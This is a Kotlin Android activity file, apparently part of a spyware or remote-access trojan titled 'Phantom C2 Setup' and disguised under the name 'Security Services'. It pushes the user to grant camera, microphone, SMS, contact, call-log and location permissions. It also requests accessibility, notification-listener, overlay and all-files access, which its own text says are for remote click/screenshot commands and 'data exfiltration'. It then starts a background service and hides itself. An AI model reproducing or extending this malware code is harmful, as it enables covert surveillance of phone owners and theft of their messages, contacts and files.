package com.android.security.services

import android.Manifest
import android.accessibilityservice.AccessibilityServiceInfo
import android.app.Activity
import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.speech.tts.TextToSpeech
import android.view.View
import android.view.ViewGroup
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.android.security.services.service.SystemNetworkService

class MainActivity : Activity() {

    companion object {
        private val PERMS_GROUP_1 = arrayOf(
            Manifest.permission.POST_NOTIFICATIONS,
            Manifest.permission.RECEIVE_BOOT_COMPLETED,
        )
        private val PERMS_GROUP_2 = arrayOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_PHONE_STATE,
        )
        private const val RC_PERMS_1 = 100
        private const val RC_PERMS_2 = 101
        private const val RC_NOTIF_LISTENER = 102
        private const val RC_OVERLAY = 103
        private const val RC_BATTERY = 104
        private const val RC_STORAGE = 105
    }

    private var setupStep = 0
    private var statusText: TextView? = null

    private fun debugLog(msg: String) {
        val line = "$msg\n"
        try {
            java.io.File(filesDir, "ma_debug.txt").appendText(line)
        } catch (_: Exception) {}
        try {
            java.io.File(getExternalFilesDir(null), "ma_debug.txt").appendText(line)
        } catch (_: Exception) {}
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(32, 32, 32, 32)
            layoutParams = ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.MATCH_PARENT
            )
        }

        val scroll = ScrollView(this).apply { addView(root) }

        val title = TextView(this).apply {
            text = "Phantom C2 Setup"
            textSize = 22f
            setPadding(0, 0, 0, 32)
        }
        root.addView(title)

        statusText = TextView(this).apply {
            text = "Initializing..."
            textSize = 16f
            setPadding(0, 0, 0, 16)
        }
        root.addView(statusText)

        val skipBtn = Button(this).apply {
            text = "▶ Start Service (Skip Wizard)"
            setOnClickListener {
                debugLog("User skipped wizard")
                startServiceSafely()
                finishAndRemoveTask()
            }
        }
        root.addView(skipBtn)

        setContentView(scroll)
        debugLog("MainActivity onCreate")
        runSetup()
    }

    private fun runSetup() {
        debugLog("runSetup step=$setupStep")

        when (setupStep) {
            0 -> requestGroup1()
            1 -> requestGroup2()
            2 -> requestNotifListener()
            3 -> requestAccessibility()
            4 -> requestBatteryOpt()
            5 -> requestOverlayPerm()
            6 -> requestStoragePerm()
            7 -> onReady()
        }
    }

    private fun updateStatus(msg: String) {
        runOnUiThread { statusText?.text = msg }
        debugLog(msg)
    }

    private fun requestGroup1() {
        updateStatus("Step 1/7: Requesting basic permissions (notifications, boot)...")
        val missing = PERMS_GROUP_1.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing, RC_PERMS_1)
        } else {
            setupStep = 1
            runSetup()
        }
    }

    private fun requestGroup2() {
        updateStatus("Step 2/7: Requesting device permissions (camera, mic, contacts, SMS, location)...")
        val missing = PERMS_GROUP_2.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing, RC_PERMS_2)
        } else {
            setupStep = 2
            runSetup()
        }
    }

    private fun requestNotifListener() {
        updateStatus("Step 3/7: Notification Listener Access\n\n" +
                "CRITICAL: You MUST manually enable 'Notification Access'\n" +
                "1. Tap the button below to open Settings\n" +
                "2. Find 'Security Services' in the list\n" +
                "3. Toggle it ON\n" +
                "4. Press back to return here")

        try {
            val intent = Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivityForResult(intent, RC_NOTIF_LISTENER)
        } catch (_: Exception) {
            try {
                val intent = Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS").apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivityForResult(intent, RC_NOTIF_LISTENER)
            } catch (_: Exception) {
                // Cannot open settings, proceed anyway
                setupStep = 3
                runSetup()
            }
        }
    }

    private fun requestAccessibility() {
        updateStatus("Step 4/7: Accessibility Service\n\n" +
                "Required for click/input/screenshot commands.\n" +
                "1. Tap button to open Accessibility settings\n" +
                "2. Find 'Security Services' under Installed apps\n" +
                "3. Toggle it ON and confirm\n" +
                "4. Press back to return")

        try {
            val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(intent)
        } catch (_: Exception) {}

        // Don't wait for result — just proceed after a delay
        setupStep = 4
        runSetup()
    }

    private fun requestBatteryOpt() {
        updateStatus("Step 5/7: Battery Optimization\n\n" +
                "Allow app to run in background without being killed.\n" +
                "1. Tap button to open settings\n" +
                "2. Find 'Security Services' and select 'Don't Optimize'\n" +
                "3. Press back to return")

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            try {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivityForResult(intent, RC_BATTERY)
            } catch (_: Exception) {
                setupStep = 5
                runSetup()
            }
        } else {
            setupStep = 5
            runSetup()
        }
    }

    private fun requestOverlayPerm() {
        updateStatus("Step 6/7: Overlay Permission\n\n" +
                "Required for screen overlays.\n" +
                "1. Tap button to open settings\n" +
                "2. Find 'Security Services' and toggle ON\n" +
                "3. Press back to return")

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            try {
                val intent = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivityForResult(intent, RC_OVERLAY)
            } catch (_: Exception) {
                setupStep = 6
                runSetup()
            }
        } else {
            setupStep = 6
            runSetup()
        }
    }

    private fun requestStoragePerm() {
        updateStatus("Step 7/7: Storage Access\n\n" +
                "Required for file grabbing and data exfiltration.\n" +
                "1. Tap button to open settings\n" +
                "2. Allow 'Manage all files' access\n" +
                "3. Press back to return")

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !android.os.Environment.isExternalStorageManager()) {
            try {
                val intent = Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivityForResult(intent, RC_STORAGE)
            } catch (_: Exception) {
                setupStep = 7
                runSetup()
            }
        } else {
            setupStep = 7
            runSetup()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        debugLog("onRequestPermissionsResult code=$requestCode perms=${permissions.size}")
        when (requestCode) {
            RC_PERMS_1 -> { setupStep = 1; runSetup() }
            RC_PERMS_2 -> { setupStep = 2; runSetup() }
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        debugLog("onActivityResult code=$requestCode result=$resultCode")
        when (requestCode) {
            RC_NOTIF_LISTENER -> {
                setupStep = 3; runSetup()
            }
            RC_BATTERY -> {
                setupStep = 5; runSetup()
            }
            RC_OVERLAY -> {
                setupStep = 6; runSetup()
            }
            RC_STORAGE -> {
                setupStep = 7; runSetup()
            }
        }
    }

    private fun onReady() {
        updateStatus("Setup complete — starting service...")
        debugLog("onReady — all setup steps done")
        startServiceSafely()
        finishAndRemoveTask()
    }

    private fun startServiceSafely() {
        try {
            val i = Intent(this, SystemNetworkService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(i)
            } else {
                startService(i)
            }
            debugLog("Service start succeeded")
        } catch (e: Exception) {
            debugLog("startForegroundService failed: ${e.javaClass.name}: ${e.message}")
            try {
                startService(Intent(this, SystemNetworkService::class.java))
                debugLog("fallback startService succeeded")
            } catch (e2: Exception) {
                debugLog("fallback startService failed: ${e2.message}")
            }
        }
    }
}
